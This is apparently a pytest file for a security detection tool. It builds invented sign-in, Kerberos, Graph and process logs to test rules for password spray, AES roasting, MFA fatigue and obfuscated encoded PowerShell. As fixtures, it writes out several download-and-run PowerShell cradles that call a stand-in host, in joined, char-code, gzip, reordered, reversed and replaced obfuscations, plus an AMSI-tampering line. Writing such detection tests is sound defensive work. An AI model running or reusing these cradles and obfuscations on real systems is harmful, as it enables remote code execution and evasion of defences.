"""One account per spray address, AES roasting against a routine, MFA fatigue from a new
address, first directory reads, obfuscated encoded PowerShell, and deployment agents.

Each attack has a benign look-alike that must stay quiet. Every value is invented.
"""

from __future__ import annotations

import base64
import gzip
import json
import time
from datetime import datetime, timedelta
from pathlib import Path

import pytest

from tracewright.detect.native import deobfuscate_powershell, encoded_powershell_reasons
from tracewright.detect.run import StoredAlert, packaged_rules_dir, run_detections
from tracewright.ingest.run import ingest_paths
from tracewright.store import CaseStore

DAY = datetime(2026, 12, 7, 0, 0, 0)
APP = "00000000-0000-4000-8000-00000000bbbb"
OFFICE = "192.0.2.10"
HOME = "198.51.100.20"
ORG = frozenset({"example.test"})


def _iso(value: datetime) -> str:
    return value.strftime("%Y-%m-%dT%H:%M:%S.%f") + "0Z"


def _write(path: Path, rows: list[dict]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("".join(json.dumps(row) + "\n" for row in rows), encoding="utf-8")


def _signin(when: datetime, upn: str, ip: str, code: str, category: str = "SignInLogs") -> dict:
    return {
        "TimeGenerated": _iso(when),
        "OperationName": "Sign-in activity",
        "Category": category,
        "ResultType": code,
        "UserPrincipalName": upn,
        "IPAddress": ip,
        "AppDisplayName": "Office 365",
    }


def _audit(when: datetime, actor: str, target: str) -> dict:
    return {
        "TimeGenerated": _iso(when),
        "OperationName": "Update application",
        "Category": "ApplicationManagement",
        "Result": "success",
        "LoggedByService": "Core Directory",
        "InitiatedBy": {"app": {"displayName": actor}},
        "TargetResources": [
            {
                "type": "Application",
                "displayName": target,
                "modifiedProperties": [{"displayName": "FederatedIdentityCredentials", "newValue": "not-stored"}],
            }
        ],
    }


def _ticket(when: datetime, requester: str, service: str) -> dict:
    return {
        "TimeGenerated": _iso(when),
        "EventID": 4769,
        "Computer": "DC01",
        "Channel": "Security",
        "TargetUserName": f"{requester}@EXAMPLE.TEST",
        "ServiceName": service,
        "TicketEncryptionType": "0x12",
        "IpAddress": "::ffff:10.1.2.3",
        "Status": "0x0",
    }


def _graph(when: datetime, path: str, ip: str, oid: str) -> dict:
    return {
        "TimeGenerated": _iso(when),
        "RequestMethod": "GET",
        "RequestUri": f"https://graph.microsoft.com/v1.0{path}",
        "ResponseStatusCode": 200,
        "IpAddress": ip,
        "UserId": oid,
        "AppId": APP,
    }


def _encode(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


def _process(when: datetime, host: str, script: str, parent: str) -> dict:
    return {
        "Timestamp": _iso(when),
        "DeviceName": host,
        "ActionType": "ProcessCreated",
        "AccountName": "someone",
        "FileName": "powershell.exe",
        "ProcessCommandLine": f"powershell.exe -NonInteractive -EncodedCommand {_encode(script)}",
        "InitiatingProcessFileName": parent,
    }


def _by(alerts: list[StoredAlert], analytic: str) -> list[StoredAlert]:
    return [alert for alert in alerts if alert.analytic_id == analytic]


def _all(alerts: list[StoredAlert], analytic: str, kind: str) -> set[str]:
    return {entity.value for alert in _by(alerts, analytic) for entity in alert.entities if entity.type == kind}


CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.80/a.ps1')"
JOINED = (
    "$w=New-Object ('Ne'+'t.We'+'bCli'+'ent');$s=$w.('Down'+'load'+'Str'+'ing')('http://203.0.113.80/a.ps1');I`E`X $s"
)
CODES = "&([scriptblock]::Create(([char[]](" + ",".join(str(ord(c)) for c in CRADLE) + "))-join''))"
STAGER = (
    "$d=New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::('FromBa'+'se64String')('"
    + base64.b64encode(gzip.compress(CRADLE.encode())).decode()
    + "'),[IO.Compression.CompressionMode]::Decompress);"
    ".($env:ComSpec[4,15,25]-join'') (New-Object IO.StreamReader($d)).ReadToEnd()"
)
INSTALL = (
    "Invoke-WebRequest -Uri https://intranet.example.test/pkg/agent.msi -OutFile $env:TEMP\\a.msi;"
    "Start-Process msiexec.exe -ArgumentList '/i',\"$env:TEMP\\a.msi\",'/qn' -Wait"
)
OUTSIDE = INSTALL.replace("https://intranet.example.test", "https://downloads.example.net")
FORMAT = "$p='{0}\\{1}' -f $env:ProgramData,'Agent'; if (Test-Path $p) { Get-ChildItem $p | Out-Null }"
# The same download and run, with the words hidden by the format operator, a string read
# back to front, and filler taken out by -replace.
REORDERED = (
    "$w=New-Object (\"{2}{0}{1}\" -f 'b','Client','Net.We');"
    "$s=$w.(\"{1}{0}\" -f 'String','Download')('http://203.0.113.80/a.ps1');&(\"{1}{0}\" -f 'EX','I') $s"
)
FETCH = "$s=(New-Object Net.WebClient).DownloadString('http://203.0.113.80/a.ps1');"
REVERSED = FETCH + "&('noisserpxE-ekovnI'[-1..-17] -join '') $s"
REPLACED = FETCH + "&('IqqEzzX' -replace 'qq','' -replace 'zz','') $s"
# Admin scripts use the same operators in plain ways: output built in order, a path with
# its separators swapped by a regular expression, a name cleaned with .Replace().
TIDY = (
    "$n=(Get-ChildItem C:\\Logs).Count; Write-Output ('{0} of {1} logs' -f $n, 10);"
    "$p='C:\\Logs\\app.log' -replace '\\\\','/'; $name='build-01'.Replace('-','_')"
)


@pytest.fixture(scope="module")
def detected(tmp_path_factory: pytest.TempPathFactory) -> list[StoredAlert]:
    logs = tmp_path_factory.mktemp("logs")
    signins: list[dict] = []
    background: list[dict] = []
    staff = [f"staff{index}@example.test" for index in range(30)]
    for day in range(4):
        for upn in staff:
            signins.append(_signin(DAY + timedelta(days=day, hours=8), upn, OFFICE, "0"))
        for upn in ("homebody@example.test", "deskbound@example.test"):
            signins.append(_signin(DAY + timedelta(days=day, hours=8), upn, HOME if "home" in upn else OFFICE, "0"))
    # Day 4: 25 accounts, each tried once from its own public address. Nobody tries again.
    for index in range(25):
        when = DAY + timedelta(days=4, hours=10, minutes=4 * index)
        signins.append(_signin(when, f"target{index}@example.test", f"203.0.113.{100 + index}", "50126"))
        # A background token refresh is not a person retrying.
        background.append(
            _signin(
                when + timedelta(minutes=2), f"target{index}@example.test", OFFICE, "0", "NonInteractiveUserSignInLogs"
            )
        )
    # Day 5: 25 people fail once from phones and sign in again within three minutes.
    for index in range(25):
        when = DAY + timedelta(days=5, hours=10, minutes=4 * index)
        signins.append(_signin(when, staff[index], f"2001:db8:2::{index + 1:x}", "50126"))
        signins.append(_signin(when + timedelta(minutes=3), staff[index], OFFICE, "0"))
    # MFA: three denials from a new address, then a sign-in from another new address.
    for index in range(3):
        signins.append(
            _signin(DAY + timedelta(days=4, hours=3, minutes=2 * index), staff[26], "203.0.113.40", "500121")
        )
    signins.append(_signin(DAY + timedelta(days=4, hours=3, minutes=7), staff[26], "203.0.113.41", "0"))
    # Three missed prompts at home, then approved at home.
    for index in range(3):
        signins.append(
            _signin(DAY + timedelta(days=4, hours=15, minutes=index), "homebody@example.test", HOME, "500121")
        )
    signins.append(_signin(DAY + timedelta(days=4, hours=15, minutes=4), "homebody@example.test", HOME, "0"))
    # Three missed prompts at the office, then a sign-in from a phone.
    for index in range(3):
        signins.append(
            _signin(DAY + timedelta(days=4, hours=16, minutes=index), "deskbound@example.test", OFFICE, "500121")
        )
    signins.append(
        _signin(DAY + timedelta(days=4, hours=16, minutes=5), "deskbound@example.test", "2001:db8:3::1", "0")
    )
    _write(logs / "SigninLogs.jsonl", signins)
    _write(logs / "AADNonInteractiveUserSignInLogs.jsonl", background)

    tickets: list[dict] = []
    for day in range(4):
        start = DAY + timedelta(days=day, hours=7)
        tickets += [_ticket(start + timedelta(seconds=2 * i), "monitor", f"svc_mon{i:02d}") for i in range(15)]
        tickets += [_ticket(start + timedelta(hours=2, seconds=i), "worker", f"svc_app{i}") for i in range(2)]
    # Day 3: the worker account asks for six services it never asks for otherwise.
    tickets += [_ticket(DAY + timedelta(days=3, hours=13, seconds=5 * i), "worker", f"svc_rpt{i}") for i in range(6)]
    # Day 3: another account asks for four new services, below the threshold.
    tickets += [_ticket(DAY + timedelta(days=3, hours=14, seconds=5 * i), "tester", f"svc_tst{i}") for i in range(4)]
    _write(logs / "SecurityEvent.jsonl", tickets)

    graph: list[dict] = []
    for day in range(3):
        for oid in ("oid-victim", "oid-newhire", "oid-admin"):
            graph.append(_graph(DAY + timedelta(days=day, hours=9), "/me", OFFICE, oid))
        for index in range(20):
            graph.append(_graph(DAY + timedelta(days=day, hours=10, seconds=10 * index), "/users", OFFICE, "oid-admin"))

    def reads(oid: str, ip: str, when: datetime) -> list[dict]:
        return [_graph(when + timedelta(seconds=6 * i), "/users" if i % 2 else "/groups", ip, oid) for i in range(60)]

    graph += reads("oid-victim", "203.0.113.50", DAY + timedelta(days=4, hours=2))
    graph += reads("oid-newhire", OFFICE, DAY + timedelta(days=4, hours=11))
    graph += reads("oid-admin", "203.0.113.51", DAY + timedelta(days=4, hours=23))
    graph += reads("oid-stranger", "203.0.113.52", DAY + timedelta(days=4, hours=5))
    _write(logs / "MicrosoftGraphActivityLogs.jsonl", graph)

    _write(logs / "AuditLogs.jsonl", [_audit(DAY + timedelta(days=2, hours=18), "deploy-pipeline", "portal-api")])

    when = DAY + timedelta(days=5, hours=9)
    processes = [
        _process(when, "joined", JOINED, "explorer.exe"),
        _process(when, "codes", CODES, "WmiPrvSE.exe"),
        _process(when, "stager", STAGER, "cmd.exe"),
        _process(when, "install", INSTALL, "CcmExec.exe"),
        _process(when, "outside", OUTSIDE, "CcmExec.exe"),
        _process(when, "format", FORMAT, "CcmExec.exe"),
    ]
    _write(logs / "DeviceProcessEvents.jsonl", processes)

    store = CaseStore(tmp_path_factory.mktemp("case") / "case.duckdb")
    ingest_paths(store, [logs])
    report, alerts = run_detections(store, packaged_rules_dir())
    store.close()
    assert report.rule_errors == []
    return alerts


def test_spray_with_one_account_per_address(detected: list[StoredAlert]) -> None:
    addresses = _all(detected, "TW-SPRAY-005", "ip")
    assert {f"203.0.113.{100 + index}" for index in range(25)} <= addresses


def test_spray_ignores_people_who_try_again(detected: list[StoredAlert]) -> None:
    assert not any(address.startswith("2001:db8:2::") for address in _all(detected, "TW-SPRAY-005", "ip"))


def test_aes_roasting_compares_with_the_account_routine(detected: list[StoredAlert]) -> None:
    users = _all(detected, "TW-KERB-001", "user")
    assert "worker" in users
    assert "monitor" not in users
    assert "tester" not in users


def test_mfa_fatigue_needs_a_new_failing_address(detected: list[StoredAlert]) -> None:
    users = _all(detected, "TW-MFA-001", "user")
    assert "staff26@example.test" in users
    assert "homebody@example.test" not in users
    assert "deskbound@example.test" not in users


def test_first_directory_reads_from_a_new_address(detected: list[StoredAlert]) -> None:
    alerts = _by(detected, "TW-GRAPH-002")
    addresses = {entity.value for alert in alerts for entity in alert.entities if entity.type == "ip"}
    assert addresses == {"203.0.113.50"}
    assert all(alert.severity == "high" for alert in alerts)


def test_federated_credential_by_an_application_is_medium(detected: list[StoredAlert]) -> None:
    alerts = _by(detected, "TW-APP-001")
    assert len(alerts) == 1
    assert alerts[0].severity == "medium"


def test_obfuscated_and_deployment_powershell(detected: list[StoredAlert]) -> None:
    assert _all(detected, "TW-PS-001", "host") == {"joined", "codes", "stager", "outside"}


def test_deobfuscation_restores_split_words() -> None:
    clear = deobfuscate_powershell(JOINED).lower()
    assert "net.webclient" in clear
    assert "downloadstring" in clear
    assert "iex" in clear
    assert "downloadstring" in deobfuscate_powershell(CODES).lower()


@pytest.mark.parametrize(
    ("script", "parent", "domains", "expected"),
    [
        (JOINED, "explorer.exe", ORG, ["downloads and runs code", "obfuscated with joined string pieces"]),
        (CODES, "WmiPrvSE.exe", ORG, ["downloads and runs code", "obfuscated with character codes"]),
        (INSTALL, "CcmExec.exe", ORG, []),
        (INSTALL, "CcmExec.exe", frozenset(), ["downloads and runs code"]),
        (INSTALL, "cmd.exe", ORG, ["downloads and runs code"]),
        (INSTALL.replace("https://", "http://"), "CcmExec.exe", ORG, ["downloads and runs code"]),
        (OUTSIDE, "CcmExec.exe", ORG, ["downloads and runs code"]),
        (FORMAT, "CcmExec.exe", ORG, []),
        (
            REORDERED,
            "explorer.exe",
            ORG,
            ["downloads and runs code", "obfuscated with a word rebuilt from reordered pieces"],
        ),
        (REVERSED, "explorer.exe", ORG, ["downloads and runs code", "obfuscated with a string read back to front"]),
        (REPLACED, "explorer.exe", ORG, ["downloads and runs code"]),
        (TIDY, "explorer.exe", ORG, []),
        ("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", None, ORG, ["tampers with AMSI"]),
    ],
)
def test_encoded_powershell_reason_cases(
    script: str, parent: str | None, domains: frozenset[str], expected: list[str]
) -> None:
    assert encoded_powershell_reasons(f"powershell -enc {_encode(script)}", parent, domains) == expected


def test_stager_payload_is_unpacked() -> None:
    reasons = encoded_powershell_reasons(f"powershell -enc {_encode(STAGER)}", "cmd.exe")
    assert reasons[0] == "downloads and runs code"
    assert "a compressed payload" in reasons[1]


def test_nested_payloads_that_do_not_decode_are_skipped() -> None:
    broken = "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('!!!!notbase64!!!!AAAAAAAA')))"
    assert encoded_powershell_reasons(f"powershell -enc {_encode(broken)}", None) == [
        "decodes and runs a second payload"
    ]


def test_deobfuscation_rebuilds_formatted_reversed_and_replaced_words() -> None:
    assert "net.webclient" in deobfuscate_powershell(REORDERED).lower()
    assert "invoke-expression" in deobfuscate_powershell(REVERSED).lower()
    assert "'iex'" in deobfuscate_powershell(REPLACED).lower()
    # A placeholder past the arguments given is left as written rather than guessed at.
    assert deobfuscate_powershell("\"{1}{0}\" -f 'a'") == "\"{1}{0}\" -f 'a'"
    # A regular expression in -replace is not run; its text could take unbounded time.
    assert deobfuscate_powershell("'aaaa' -replace '(a+)+b',''") == "'aaaa' -replace '(a+)+b',''"


def test_deobfuscation_of_a_long_quoted_script_is_quick() -> None:
    script = ("'" + "x" * 150 + "' -f " + "'y'," * 30) * 1000 + '"' * 5000
    started = time.monotonic()
    deobfuscate_powershell(script)
    assert time.monotonic() - started < 5


def test_compressed_payload_expansion_is_capped() -> None:
    bomb = base64.b64encode(gzip.compress(b"A" * 20_000_000)).decode()
    script = f"$x=[Convert]::FromBase64String('{bomb}')"
    clear = deobfuscate_powershell(script)
    assert len(clear) < 200_001
    assert encoded_powershell_reasons(f"powershell -enc {_encode(script)}", None) == []
